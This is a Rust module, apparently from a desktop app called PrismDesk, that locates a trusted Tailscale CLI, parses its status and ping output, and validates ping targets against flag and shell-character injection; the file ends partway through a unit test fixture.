use std::io::Read;
use std::net::IpAddr;
use std::path::{Component, Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

use regex::Regex;
use serde_json::Value;

use crate::config;
use crate::logger;
use crate::models::{
    ConnectionType, LogComponent, LogLevel, NetworkProviderMode, PairedHost, PingResult,
    TailscalePeer, TailscaleStatus,
};

#[cfg(windows)]
use std::os::windows::process::CommandExt;

#[cfg(windows)]
pub(crate) const CREATE_NO_WINDOW: u32 = 0x0800_0000;

const MAX_CAPTURE_BYTES: u64 = 2 * 1024 * 1024;
const STATUS_TIMEOUT: Duration = Duration::from_secs(5);
const PREFS_TIMEOUT: Duration = Duration::from_secs(3);

#[cfg(windows)]
const TRUSTED_WINDOWS_CLI_PATHS: &[&str] = &[
    r"C:\Program Files\Tailscale\tailscale.exe",
    r"C:\Program Files (x86)\Tailscale\tailscale.exe",
];

#[derive(Debug, Clone)]
pub(crate) struct CommandOutput {
    pub success: bool,
    pub stdout: String,
    pub stderr: String,
    pub timed_out: bool,
}

/// Runs a subprocess with `CREATE_NO_WINDOW` (on Windows), bounded pipe readers
/// (avoiding OS pipe deadlocks on large outputs), and a hard wall-clock timeout.
pub(crate) fn run_command_with_timeout(
    program: &Path,
    args: &[&str],
    timeout: Duration,
) -> Result<CommandOutput, String> {
    let mut cmd = Command::new(program);
    cmd.args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    #[cfg(windows)]
    {
        cmd.creation_flags(CREATE_NO_WINDOW);
    }

    let mut child = cmd
        .spawn()
        .map_err(|e| format!("Failed to spawn '{}': {}", program.display(), e))?;

    let stdout_pipe = child.stdout.take();
    let stderr_pipe = child.stderr.take();

    let stdout_handle = std::thread::spawn(move || -> Vec<u8> {
        let mut buf = Vec::new();
        if let Some(pipe) = stdout_pipe {
            let _ = pipe.take(MAX_CAPTURE_BYTES).read_to_end(&mut buf);
        }
        buf
    });

    let stderr_handle = std::thread::spawn(move || -> Vec<u8> {
        let mut buf = Vec::new();
        if let Some(pipe) = stderr_pipe {
            let _ = pipe.take(MAX_CAPTURE_BYTES).read_to_end(&mut buf);
        }
        buf
    });

    let deadline = Instant::now() + timeout;
    let mut exit_status = None;
    let mut timed_out = false;

    loop {
        match child.try_wait() {
            Ok(Some(status)) => {
                exit_status = Some(status);
                break;
            }
            Ok(None) => {
                if Instant::now() >= deadline {
                    timed_out = true;
                    let _ = child.kill();
                    let _ = child.wait();
                    break;
                }
                std::thread::sleep(Duration::from_millis(20));
            }
            Err(e) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!("Failed while waiting for '{}': {}", program.display(), e));
            }
        }
    }

    let stdout_bytes = stdout_handle.join().unwrap_or_default();
    let stderr_bytes = stderr_handle.join().unwrap_or_default();

    Ok(CommandOutput {
        success: !timed_out && exit_status.map(|s| s.success()).unwrap_or(false),
        stdout: String::from_utf8_lossy(&stdout_bytes).into_owned(),
        stderr: String::from_utf8_lossy(&stderr_bytes).into_owned(),
        timed_out,
    })
}

/// Validates that a candidate Tailscale binary path is absolute, has no parent-dir
/// traversal, has an expected executable filename, and does not live in a writable
/// temp/downloads/public directory.
pub fn is_trusted_tailscale_path(path: &Path) -> bool {
    let raw = path.to_string_lossy();
    is_trusted_tailscale_path_str(&raw)
}

pub fn is_trusted_tailscale_path_str(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() || trimmed.contains('\0') {
        return false;
    }

    let lower = trimmed.to_ascii_lowercase();
    let normalized = lower.replace('/', "\\");

    if normalized.contains("\\..\\")
        || normalized.ends_with("\\..")
        || normalized.starts_with("..\\")
        || normalized == ".."
        || normalized.starts_with(".\\")
    {
        return false;
    }

    let is_windows_abs = normalized.len() >= 3
        && normalized.as_bytes()[0].is_ascii_alphabetic()
        && &normalized[1..3] == ":\\";
    let is_unix_abs = trimmed.starts_with('/');

    if !is_windows_abs && !is_unix_abs {
        return false;
    }

    if normalized.starts_with("\\\\") {
        return false;
    }

    const UNTRUSTED_SEGMENTS: &[&str] = &[
        "\\temp\\",
        "\\tmp\\",
        "\\downloads\\",
        "\\desktop\\",
        "\\documents\\",
        "\\users\\public\\",
        "\\appdata\\local\\temp\\",
        "\\inetcache\\",
        "\\recycle.bin\\",
    ];
    if UNTRUSTED_SEGMENTS.iter().any(|seg| normalized.contains(seg)) {
        return false;
    }

    let file_name = normalized.rsplit('\\').next().unwrap_or_default();

    if is_windows_abs {
        if file_name != "tailscale.exe" && file_name != "tailscale-ipn.exe" {
            return false;
        }
        let in_trusted_root = normalized.contains(":\\program files\\tailscale\\")
            || normalized.contains(":\\program files (x86)\\tailscale\\")
            || normalized.contains(":\\program files\\")
            || normalized.contains(":\\program files (x86)\\")
            || normalized.contains(":\\programdata\\tailscale\\")
            || normalized.contains(":\\windows\\system32\\");
        return in_trusted_root;
    }

    if file_name != "tailscale" {
        return false;
    }
    Path::new(trimmed)
        .components()
        .all(|c| !matches!(c, Component::ParentDir))
        && (trimmed.starts_with("/usr/bin/")
            || trimmed.starts_with("/usr/local/bin/")
            || trimmed.starts_with("/opt/homebrew/bin/"))
}

/// Parses `sc qc Tailscale` output to derive the sibling `tailscale.exe` CLI path
/// from the registered `BINARY_PATH_NAME` (typically `tailscaled.exe`).
pub fn parse_sc_qc_binary_path(output: &str) -> Option<PathBuf> {
    for line in output.lines() {
        let trimmed = line.trim();
        let upper = trimmed.to_ascii_uppercase();
        if !upper.starts_with("BINARY_PATH_NAME") {
            continue;
        }
        let after_colon = trimmed.split_once(':')?.1.trim();
        if after_colon.is_empty() {
            return None;
        }

        let exe_str = if let Some(rest) = after_colon.strip_prefix('"') {
            rest.split_once('"')?.0.trim()
        } else if let Some(idx) = after_colon.to_ascii_lowercase().find(".exe") {
            after_colon[..idx + 4].trim()
        } else {
            after_colon.split_whitespace().next()?.trim()
        };

        if exe_str.is_empty() {
            return None;
        }

        let lower = exe_str.to_ascii_lowercase();
        let cli_str = if lower.ends_with("\\tailscaled.exe") {
            let prefix = &exe_str[..exe_str.len() - "tailscaled.exe".len()];
            format!("{}tailscale.exe", prefix)
        } else if lower.ends_with("/tailscaled.exe") {
            let prefix = &exe_str[..exe_str.len() - "tailscaled.exe".len()];
            format!("{}tailscale.exe", prefix)
        } else {
            exe_str.to_string()
        };

        if is_trusted_tailscale_path_str(&cli_str) {
            return Some(PathBuf::from(cli_str));
        }
        return None;
    }
    None
}

/// Discovers a trusted system Tailscale CLI executable without ever executing untrusted paths.
pub fn find_trusted_tailscale_cli() -> Option<PathBuf> {
    #[cfg(windows)]
    {
        for candidate in TRUSTED_WINDOWS_CLI_PATHS {
            let p = PathBuf::from(candidate);
            if p.is_file() && is_trusted_tailscale_path(&p) {
                return Some(p);
            }
        }

        let sc_exe = Path::new(r"C:\Windows\System32\sc.exe");
        if sc_exe.is_file() {
            if let Ok(out) = run_command_with_timeout(sc_exe, &["qc", "Tailscale"], PREFS_TIMEOUT) {
                if out.success {
                    if let Some(cli) = parse_sc_qc_binary_path(&out.stdout) {
                        if cli.is_file() && is_trusted_tailscale_path(&cli) {
                            return Some(cli);
                        }
                    }
                }
            }
        }

        if let Ok(path_var) = std::env::var("PATH") {
            for dir in std::env::split_paths(&path_var) {
                let candidate = dir.join("tailscale.exe");
                if candidate.is_file() && is_trusted_tailscale_path(&candidate) {
                    return Some(candidate);
                }
            }
        }
        None
    }

    #[cfg(not(windows))]
    {
        for candidate in [
            "/usr/bin/tailscale",
            "/usr/local/bin/tailscale",
            "/opt/homebrew/bin/tailscale",
        ] {
            let p = PathBuf::from(candidate);
            if p.is_file() && is_trusted_tailscale_path(&p) {
                return Some(p);
            }
        }
        None
    }
}

/// Strictly validates a target Tailscale IP or MagicDNS hostname to prevent
/// CLI flag injection or shell metacharacter injection.
pub fn validate_tailscale_target(target: &str) -> Result<String, String> {
    let trimmed = target.trim();
    if trimmed.is_empty() {
        return Err("目标地址不能为空".to_string());
    }
    if trimmed.len() > 253 {
        return Err("目标地址长度超过限制（最大 253 字符）".to_string());
    }
    if trimmed.starts_with('-') {
        return Err("非法目标地址：不能以 '-' 开头".to_string());
    }
    if trimmed
        .bytes()
        .any(|b| b.is_ascii_control() || b.is_ascii_whitespace())
    {
        return Err("非法目标地址：包含空白或控制字符".to_string());
    }

    const FORBIDDEN_CHARS: &[char] = &[
        ';', '&', '|', '$', '`', '(', ')', '<', '>', '"', '\'', '\\', '/', '%', '!', '^', '{',
        '}', '[', ']', '*', '?', '~', '=', ',', '#', '@',
    ];
    if trimmed.chars().any(|c| FORBIDDEN_CHARS.contains(&c)) {
        return Err("非法目标地址：包含不允许的特殊字符".to_string());
    }

    if trimmed.parse::<IpAddr>().is_ok() {
        return Ok(trimmed.to_string());
    }

    let host = trimmed.strip_suffix('.').unwrap_or(trimmed);
    if host.is_empty() || host.contains(':') {
        return Err("非法目标地址：无效的 IP 或主机名格式".to_string());
    }

    for label in host.split('.') {
        if label.is_empty() || label.len() > 63 {
            return Err("非法目标地址：主机名标签长度无效".to_string());
        }
        if label.starts_with('-') || label.ends_with('-') {
            return Err("非法目标地址：主机名标签不能以 '-' 开头或结尾".to_string());
        }
        if !label
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-')
        {
            return Err("非法目标地址：主机名仅允许字母、数字、连字符和点".to_string());
        }
    }

    Ok(trimmed.to_string())
}

/// Extracts paired host IPs strictly from PrismDesk's unified `prismdesk.json` entries,
/// requiring a non-empty `cert_fingerprint` so unpaired records are never marked paired.
pub fn paired_host_ips_from_config_entries(hosts: &[PairedHost]) -> Vec<String> {
    let mut ips = Vec::new();
    for host in hosts {
        let ip = host.host_ip.trim();
        let fp = host.cert_fingerprint.trim();
        if ip.is_empty() || fp.is_empty() {
            continue;
        }
        if !ips.iter().any(|existing: &String| existing.eq_ignore_ascii_case(ip)) {
            ips.push(ip.to_string());
        }
    }
    ips
}

fn non_empty_str(obj: &Value, key: &str) -> Option<String> {
    obj.get(key)
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(ToOwned::to_owned)
}

fn extract_preferred_tailscale_ip(node: &Value) -> String {
    let Some(ips) = node.get("TailscaleIPs").and_then(|v| v.as_array()) else {
        return String::new();
    };
    let mut fallback = None;
    for ip_val in ips {
        if let Some(ip) = ip_val.as_str().map(str::trim).filter(|s| !s.is_empty()) {
            if ip.contains('.') && !ip.contains(':') {
                return ip.to_string();
            }
            if fallback.is_none() {
                fallback = Some(ip.to_string());
            }
        }
    }
    fallback.unwrap_or_default()
}

fn classify_peer_connection(
    node: &Value,
    is_self: bool,
    online: bool,
) -> (ConnectionType, Option<String>) {
    let relay = non_empty_str(node, "Relay");
    if is_self {
        return if online {
            (ConnectionType::Direct, relay)
        } else {
            (ConnectionType::Unknown, None)
        };
    }

    if !online {
        return (ConnectionType::Unknown, None);
    }

    if let Some(peer_relay) =
        non_empty_str(node, "PeerRelay").or_else(|| non_empty_str(node, "PeerRelayAddr"))
    {
        return (ConnectionType::PeerRelay, Some(peer_relay));
    }
    if node
        .get("UsingPeerRelay")
        .and_then(|v| v.as_bool())
        .unwrap_or(false)
    {
        return (ConnectionType::PeerRelay, relay);
    }

    if let Some(cur_addr) = non_empty_str(node, "CurAddr") {
        let lower = cur_addr.to_ascii_lowercase();
        if lower.contains("peer-relay")
            || lower.contains("peer_relay")
            || lower.contains("vni:")
        {
            return (ConnectionType::PeerRelay, Some(cur_addr));
        }
        if lower.starts_with("derp") {
            return (ConnectionType::Derp, relay.or(Some(cur_addr)));
        }
        return (ConnectionType::Direct, relay);
    }

    if let Some(r) = relay {
        return (ConnectionType::Derp, Some(r));
    }

    (ConnectionType::Unknown, None)
}

fn is_taildrop_capable(
    node: &Value,
    is_self: bool,
    online: bool,
    self_user_id: Option<i64>,
) -> bool {
    if is_self || !online {
        return false;
    }

    let has_tags = node
        .get("Tags")
        .and_then(|v| v.as_array())
        .map(|arr| !arr.is_empty())
        .unwrap_or(false);
    if has_tags {
        return false;
    }

    let is_sharee = node
        .get("ShareeNode")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    if is_sharee {
        return false;
    }

    let peer_uid = node.get("UserID").and_then(|v| v.as_i64());
    match (self_user_id, peer_uid) {
        (Some(su), Some(pu)) if su > 0 && pu == su => true,
        _ => false,
    }
}

fn parse_last_seen(node: &Value, online: bool) -> Option<String> {
    if online {
        return None;
    }
    non_empty_str(node, "LastSeen").filter(|ts| !ts.starts_with("0001-01-01"))
}

fn resolve_peer_display_name(
    host_name: Option<&str>,
    dns_name: &str,
    tailscale_ip: &str,
    fallback_id: &str,
) -> String {
    let host = host_name.map(str::trim).filter(|s| !s.is_empty());
    let dns_short = dns_name
        .trim()
        .trim_end_matches('.')
        .split('.')
        .next()
        .map(str::trim)
        .filter(|s| !s.is_empty());

    if let Some(dns) = dns_short {
        if let Some(h) = host {
            if dns.eq_ignore_ascii_case(h) {
                return h.to_string();
            }
        }
        return dns.to_string();
    }

    if let Some(h) = host {
        return h.to_string();
    }

    let ip = tailscale_ip.trim();
    if !ip.is_empty() {
        return ip.to_string();
    }

    fallback_id.to_string()
}

fn parse_peer_node(
    node: &Value,
    fallback_id: &str,
    is_self: bool,
    self_user_id: Option<i64>,
    backend_running: bool,
    paired_ips: &[String],
) -> TailscalePeer {
    let id = non_empty_str(node, "ID").unwrap_or_else(|| fallback_id.to_string());
    let dns_name = non_empty_str(node, "DNSName").unwrap_or_default();
    let tailscale_ip = extract_preferred_tailscale_ip(node);
    let raw_hostname = non_empty_str(node, "HostName");
    let hostname = resolve_peer_display_name(
        raw_hostname.as_deref(),
        &dns_name,
        &tailscale_ip,
        &id,
    );

    let os = non_empty_str(node, "OS").unwrap_or_else(|| "unknown".to_string());
    let online = node
        .get("Online")
        .and_then(|v| v.as_bool())
        .unwrap_or(is_self && backend_running);
    let active = node
        .get("Active")
        .and_then(|v| v.as_bool())
        .unwrap_or(is_self && online);

    let (connection_type, relay) = classify_peer_connection(node, is_self, online);
    let taildrop_capable = is_taildrop_capable(node, is_self, online, self_user_id);
    let last_seen = parse_last_seen(node, online);
    let paired = !tailscale_ip.is_empty()
        && paired_ips
            .iter()
            .any(|ip| ip.eq_ignore_ascii_case(&tailscale_ip));

    TailscalePeer {
        id,
        hostname,
        dns_name,
        tailscale_ip,
        os,
        online,
        active,
        connection_type,
        relay,
        tailscale_rtt_ms: None,
        is_self,
        taildrop_capable,
        paired,
        last_seen,
    }
}

/// Version-tolerant parser for `tailscale status --json`.
/// Never panics on missing, null, or unexpectedly typed fields.
pub fn parse_tailscale_status_json(
    json_str: &str,
    unattended_enabled: Option<bool>,
    paired_ips: &[String],
) -> Result<TailscaleStatus, String> {
    let root: Value = serde_json::from_str(json_str)
        .map_err(|e| format!("解析 tailscale status --json 失败: {}", e))?;

    let backend_state = root
        .get("BackendState")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .unwrap_or("");

    let tailnet_name = root
        .get("CurrentTailnet")
        .and_then(|v| v.get("Name"))
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .map(ToOwned::to_owned)
        .or_else(|| non_empty_str(&root, "MagicDNSSuffix"));

    let running = matches!(
        backend_state,
        "Running" | "NeedsLogin" | "NeedsMachineAuth" | "Starting"
    );
    let needs_approval = backend_state == "NeedsMachineAuth";
    let logged_in = match backend_state {
        "Running" | "NeedsMachineAuth" => true,
        "NeedsLogin" | "NoState" | "" => false,
        "Stopped" => tailnet_name.is_some(),
        _ => tailnet_name.is_some(),
    };

    let self_user_id = root
        .get("Self")
        .and_then(|s| s.get("UserID"))
        .and_then(|v| v.as_i64());

    let self_node = root.get("Self").filter(|v| v.is_object()).map(|v| {
        parse_peer_node(
            v,
            "self",
            true,
            self_user_id,
            backend_state == "Running",
            paired_ips,
        )
    });

    let mut peers = Vec::new();
    if let Some(peer_map) = root.get("Peer").and_then(|v| v.as_object()) {
        for (node_key, peer_val) in peer_map {
            if !peer_val.is_object() {
                continue;
            }
            peers.push(parse_peer_node(
                peer_val,
                node_key,
                false,
                self_user_id,
                false,
                paired_ips,
            ));
        }
    }

    peers.sort_by(|a, b| {
        b.online
            .cmp(&a.online)
            .then_with(|| {
                a.hostname
                    .to_ascii_lowercase()
                    .cmp(&b.hostname.to_ascii_lowercase())
            })
            .then_with(|| a.tailscale_ip.cmp(&b.tailscale_ip))
    });

    let error = match backend_state {
        "NeedsLogin" => Some("Tailscale 尚未登录，请点击登录以接入您的 tailnet。".to_string()),
        "NeedsMachineAuth" => {
            Some("当前设备正在等待 tailnet 管理员审批（NeedsMachineAuth）。".to_string())
        }
        "Stopped" => Some("Tailscale 连接已停止（Stopped）。".to_string()),
        "NoState" | "" => Some("未能读取有效的 Tailscale BackendState。".to_string()),
        _ => None,
    };

    Ok(TailscaleStatus {
        installed: true,
        running,
        logged_in,
        needs_approval,
        unattended_enabled,
        tailnet_name,
        self_node,
        peers,
        error,
        active_provider: NetworkProviderMode::SystemTailscale,
        configured_provider: NetworkProviderMode::SystemTailscale,
        embedded_available: false,
        embedded_running: false,
        system_tailscale_installed: true,
        system_tailscale_logged_in: logged_in,
        auth_url: None,
        account_email: None,
        control_url: None,
        host_relay_active: false,
        tun_active: false,
        tun_adapter_name: None,
        tun_capable: false,
        tun_blocked_reason: None,
        system_tailscale_service_running: false,
        backend_state: if backend_state.is_empty() {
            None
        } else {
            Some(backend_state.to_string())
        },
        needs_login: backend_state == "NeedsLogin",
    })
}

/// Parses `tailscale debug prefs` JSON for the `ForceDaemon` (Run unattended) setting.
pub fn parse_debug_prefs_unattended(json_str: &str) -> Option<bool> {
    let val: Value = serde_json::from_str(json_str).ok()?;
    val.get("ForceDaemon").and_then(|v| v.as_bool())
}

/// Read-only check for Tailscale's unattended mode preference on Windows.
fn detect_unattended_mode(cli_path: &Path) -> Option<bool> {
    if let Ok(out) = run_command_with_timeout(cli_path, &["debug", "prefs"], PREFS_TIMEOUT) {
        if out.success {
            if let Some(enabled) = parse_debug_prefs_unattended(&out.stdout) {
                return Some(enabled);
            }
        }
    }

    #[cfg(windows)]
    {
        let reg_exe = Path::new(r"C:\Windows\System32\reg.exe");
        if reg_exe.is_file() {
            if let Ok(out) = run_command_with_timeout(
                reg_exe,
                &[
                    "query",
                    r"HKLM\SOFTWARE\Tailscale IPN",
                    "/v",
                    "UnattendedMode",
                ],
                PREFS_TIMEOUT,
            ) {
                if out.success {
                    let lower = out.stdout.to_ascii_lowercase();
                    if lower.contains("always") || lower.contains("0x1") {
                        return Some(true);
                    }
                    if lower.contains("never") || lower.contains("0x0") {
                        return Some(false);
                    }
                }
            }
        }
    }

    None
}

/// Synchronous read-only query of system Tailscale status (reusable by `diagnostics.rs`).
/// Paired status is read strictly from PrismDesk's unified `%LOCALAPPDATA%\PrismDesk\prismdesk.json`.
pub fn query_tailscale_status_sync() -> TailscaleStatus {
    let Some(cli_path) = find_trusted_tailscale_cli() else {
        return TailscaleStatus {
            installed: false,
            running: false,
            logged_in: false,
            needs_approval: false,
            unattended_enabled: None,
            tailnet_name: None,
            self_node: None,
            peers: Vec::new(),
            error: Some(
                "未检测到系统级 Tailscale，请先安装并登录官方 Tailscale 客户端作为组网底座。"
                    .to_string(),
            ),
            active_provider: NetworkProviderMode::SystemTailscale,
            configured_provider: NetworkProviderMode::SystemTailscale,
            embedded_available: false,
            embedded_running: false,
            system_tailscale_installed: false,
            system_tailscale_logged_in: false,
            auth_url: None,
            account_email: None,
            control_url: None,
            host_relay_active: false,
            tun_active: false,
            tun_adapter_name: None,
            tun_capable: false,
            tun_blocked_reason: None,
            system_tailscale_service_running: false,
            backend_state: None,
            needs_login: false,
        };
    };

    let output = match run_command_with_timeout(&cli_path, &["status", "--json"], STATUS_TIMEOUT) {
        Ok(out) => out,
        Err(err) => {
            logger::log_entry(
                LogLevel::Warn,
                LogComponent::Network,
                "prismdesk::tailscale",
                format!("执行 tailscale status 失败: {}", err),
            );
            return TailscaleStatus {
                installed: true,
                running: false,
                logged_in: false,
                needs_approval: false,
                unattended_enabled: None,
                tailnet_name: None,
                self_node: None,
                peers: Vec::new(),
                error: Some(format!("执行 tailscale status 失败: {}", err)),
                active_provider: NetworkProviderMode::SystemTailscale,
                configured_provider: NetworkProviderMode::SystemTailscale,
                embedded_available: false,
                embedded_running: false,
                system_tailscale_installed: true,
                system_tailscale_logged_in: false,
                auth_url: None,
                account_email: None,
                control_url: None,
                host_relay_active: false,
                tun_active: false,
                tun_adapter_name: None,
                tun_capable: false,
                tun_blocked_reason: None,
                system_tailscale_service_running: false,
                backend_state: None,
                needs_login: false,
            };
        }
    };

    if output.timed_out {
        logger::log_entry(
            LogLevel::Warn,
            LogComponent::Network,
            "prismdesk::tailscale",
            "查询 tailscale status --json 超时（>5s）",
        );
        return TailscaleStatus {
            installed: true,
            running: false,
            logged_in: false,
            needs_approval: false,
            unattended_enabled: None,
            tailnet_name: None,
            self_node: None,
            peers: Vec::new(),
            error: Some(
                "查询 tailscale status --json 超时（>5s），请检查 Tailscale 服务状态。".to_string(),
            ),
            active_provider: NetworkProviderMode::SystemTailscale,
            configured_provider: NetworkProviderMode::SystemTailscale,
            embedded_available: false,
            embedded_running: false,
            system_tailscale_installed: true,
            system_tailscale_logged_in: false,
            auth_url: None,
            account_email: None,
            control_url: None,
            host_relay_active: false,
            tun_active: false,
            tun_adapter_name: None,
            tun_capable: false,
            tun_blocked_reason: None,
            system_tailscale_service_running: false,
            backend_state: None,
            needs_login: false,
        };
    }

    let trimmed_stdout = output.stdout.trim();
    if trimmed_stdout.is_empty() {
        let stderr_msg = output.stderr.trim();
        let err_text = if stderr_msg.is_empty() {
            "Tailscale 未返回状态数据，可能服务未启动。".to_string()
        } else {
            format!("Tailscale 服务未就绪: {}", stderr_msg)
        };
        return TailscaleStatus {
            installed: true,
            running: false,
            logged_in: false,
            needs_approval: false,
            unattended_enabled: None,
            tailnet_name: None,
            self_node: None,
            peers: Vec::new(),
            error: Some(err_text),
            active_provider: NetworkProviderMode::SystemTailscale,
            configured_provider: NetworkProviderMode::SystemTailscale,
            embedded_available: false,
            embedded_running: false,
            system_tailscale_installed: true,
            system_tailscale_logged_in: false,
            auth_url: None,
            account_email: None,
            control_url: None,
            host_relay_active: false,
            tun_active: false,
            tun_adapter_name: None,
            tun_capable: false,
            tun_blocked_reason: None,
            system_tailscale_service_running: false,
            backend_state: None,
            needs_login: false,
        };
    }

    let unattended = detect_unattended_mode(&cli_path);
    let paired_ips = paired_host_ips_from_config_entries(&config::list_paired_hosts_from_config());

    match parse_tailscale_status_json(trimmed_stdout, unattended, &paired_ips) {
        Ok(status) => status,
        Err(parse_err) => {
            logger::log_entry(
                LogLevel::Error,
                LogComponent::Network,
                "prismdesk::tailscale",
                &parse_err,
            );
            TailscaleStatus {
                installed: true,
                running: false,
                logged_in: false,
                needs_approval: false,
                unattended_enabled: unattended,
                tailnet_name: None,
                self_node: None,
                peers: Vec::new(),
                error: Some(parse_err),
                active_provider: NetworkProviderMode::SystemTailscale,
                configured_provider: NetworkProviderMode::SystemTailscale,
                embedded_available: false,
                embedded_running: false,
                system_tailscale_installed: true,
                system_tailscale_logged_in: false,
                auth_url: None,
                account_email: None,
                control_url: None,
                host_relay_active: false,
                tun_active: false,
                tun_adapter_name: None,
                tun_capable: false,
                tun_blocked_reason: None,
                system_tailscale_service_running: false,
                backend_state: None,
                needs_login: false,
            }
        }
    }
}

/// Parses `tailscale ping --c 1 --timeout 2s <target>` output into a structured `PingResult`.
pub fn parse_tailscale_ping_output(
    host_ip: &str,
    stdout: &str,
    stderr: &str,
    success: bool,
    timed_out: bool,
) -> PingResult {
    let combined = match (stdout.trim(), stderr.trim()) {
        ("", "") => String::new(),
        (out, "") => out.to_string(),
        ("", err) => err.to_string(),
        (out, err) => format!("{}\n{}", out, err),
    };

    if combined
        .to_ascii_lowercase()
        .contains("is local tailscale ip")
    {
        return PingResult {
            host_ip: host_ip.to_string(),
            reachable: true,
            tailscale_rtt_ms: Some(0.0),
            connection_type: ConnectionType::Direct,
            relay: None,
            raw_output: combined,
            error: None,
        };
    }

    let pong_re = Regex::new(
        r"(?i)pong\s+from\s+.*?\bvia\s+(.+?)\s+in\s+([0-9]+(?:\.[0-9]+)?)\s*(µs|us|ms|s)\b",
    )
    .expect("valid pong regex");
    let derp_re = Regex::new(r"(?i)^derp\(([^)]+)\)").expect("valid derp regex");
    let peer_relay_re =
        Regex::new(r"(?i)^peer[- ]?relay(?:\(([^)]+)\))?").expect("valid peer relay regex");

    // A cold peer often replies via DERP first, then directly. Even a timed-out
    // CLI invocation can have a valid pong before its final unanswered probe.
    for line in combined.lines().rev() {
        if let Some(caps) = pong_re.captures(line) {
            let via = caps.get(1).map(|m| m.as_str().trim()).unwrap_or("");
            let raw_num: f64 = caps
                .get(2)
                .and_then(|m| m.as_str().parse::<f64>().ok())
                .unwrap_or(0.0);
            let unit = caps
                .get(3)
                .map(|m| m.as_str().to_ascii_lowercase())
                .unwrap_or_else(|| "ms".to_string());

            let rtt_ms = match unit.as_str() {
                "ms" => raw_num,
                "us" | "µs" => raw_num / 1000.0,
                "s" => raw_num * 1000.0,
                _ => raw_num,
            };
            let rounded_ms = (rtt_ms * 100.0).round() / 100.0;

            let (connection_type, relay) = if let Some(dc) = derp_re.captures(via) {
                (
                    ConnectionType::Derp,
                    dc.get(1).map(|m| m.as_str().trim().to_string()),
                )
            } else if let Some(pc) = peer_relay_re.captures(via) {
                (
                    ConnectionType::PeerRelay,
                    pc.get(1).map(|m| m.as_str().trim().to_string()),
                )
            } else if !via.is_empty() {
                (ConnectionType::Direct, None)
            } else {
                (ConnectionType::Unknown, None)
            };

            return PingResult {
                host_ip: host_ip.to_string(),
                reachable: true,
                tailscale_rtt_ms: Some(rounded_ms),
                connection_type,
                relay,
                raw_output: combined,
                error: None,
            };
        }
    }

    let err_detail = if timed_out {
        "Tailscale ping 超时".to_string()
    } else {
        combined
            .lines()
            .map(str::trim)
            .find(|l| !l.is_empty())
            .map(ToOwned::to_owned)
            .unwrap_or_else(|| {
                if success {
                    "未能从 tailscale ping 输出解析到 RTT".to_string()
                } else {
                    "对端节点不可达或 ping 超时".to_string()
                }
            })
    };

    PingResult {
        host_ip: host_ip.to_string(),
        reachable: false,
        tailscale_rtt_ms: None,
        connection_type: ConnectionType::Unknown,
        relay: None,
        raw_output: combined,
        error: Some(err_detail),
    }
}

#[tauri::command]
pub async fn get_tailscale_status() -> Result<TailscaleStatus, String> {
    tokio::task::spawn_blocking(crate::network::query_network_status_sync)
        .await
        .map_err(|e| format!("查询网络与 Tailscale 状态任务异常: {}", e))
}

#[tauri::command]
pub async fn ping_tailscale_peer(host_ip: String) -> Result<PingResult, String> {
    let validated = validate_tailscale_target(&host_ip)?;
    tokio::task::spawn_blocking(move || {
        let result = crate::network::ping_network_peer_sync(&validated)?;

        logger::log_entry(
            if result.reachable {
                LogLevel::Info
            } else {
                LogLevel::Warn
            },
            LogComponent::Network,
            "prismdesk::tailscale",
            format!(
                "Network Ping {} -> reachable={}, type={:?}, rtt_ms={:?}",
                validated, result.reachable, result.connection_type, result.tailscale_rtt_ms
            ),
        );

        Ok(result)
    })
    .await
    .map_err(|e| format!("执行网络 Ping 任务异常: {}", e))?
}

#[tauri::command]
pub async fn open_tailscale_login() -> Result<String, String> {
    tokio::task::spawn_blocking(|| {
        let Some(cli_path) = find_trusted_tailscale_cli() else {
            return Err(
                "未检测到系统级 Tailscale，请先安装官方 Tailscale 客户端后重试。".to_string(),
            );
        };

        #[cfg(windows)]
        {
            if let Some(parent) = cli_path.parent() {
                let gui_exe = parent.join("tailscale-ipn.exe");
                if gui_exe.is_file() && is_trusted_tailscale_path(&gui_exe) {
                    Command::new(&gui_exe)
                        .stdin(Stdio::null())
                        .stdout(Stdio::null())
                        .stderr(Stdio::null())
                        .spawn()
                        .map_err(|e| format!("启动官方 Tailscale 客户端失败: {}", e))?;
                    logger::log_entry(
                        LogLevel::Info,
                        LogComponent::Network,
                        "prismdesk::tailscale",
                        "已唤起官方 tailscale-ipn.exe 客户端进行登录/审批",
                    );
                    return Ok(
                        "已唤起官方 Tailscale 客户端，请在系统托盘或浏览器中完成登录与设备审批。"
                            .to_string(),
                    );
                }
            }
        }

        let mut cmd = Command::new(&cli_path);
        cmd.arg("login")
            .stdin(Stdio::null())
            .stdout(Stdio::null())
            .stderr(Stdio::null());
        #[cfg(windows)]
        {
            cmd.creation_flags(CREATE_NO_WINDOW);
        }
        cmd.spawn()
            .map_err(|e| format!("启动 tailscale login 失败: {}", e))?;

        logger::log_entry(
            LogLevel::Info,
            LogComponent::Network,
            "prismdesk::tailscale",
            "已调用官方 tailscale login 流程",
        );

        Ok("已调用官方 Tailscale 登录流程，请在浏览器中完成账号验证。".to_string())
    })
    .await
    .map_err(|e| format!("唤起 Tailscale 登录任务异常: {}", e))?
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::AppRole;

    #[test]
    fn parses_real_world_tailscale_status_json_with_mixed_peers() {
        let sample = r#"{
            "Version": "1.78.1",
            "BackendState": "Running",
            "MagicDNSSuffix": "example.ts.net",
            "CurrentTailnet": {
                "Name": "example.ts.net",
                "MagicDNSSuffix": "example.ts.net"
            },
            "Self": {
                "ID": "self-1",
                "UserID": 4242,
                "HostName": "Desktop-A",
                "DNSName": "desktop-a.example.ts.net.",
                "OS": "windows",
                "TailscaleIPs": ["100.64.0.10", "fd7a:115c:a1e0::1"],
                "Relay": "sin",
                "Online": true
            },
            "Peer": {
                "nodekey:direct": {
                    "ID": "peer-ws",
                    "UserID": 4242,
                    "HostName": "Workstation-B",
                    "DNSName": "workstation-b.example.ts.net.",
                    "OS": "windows",
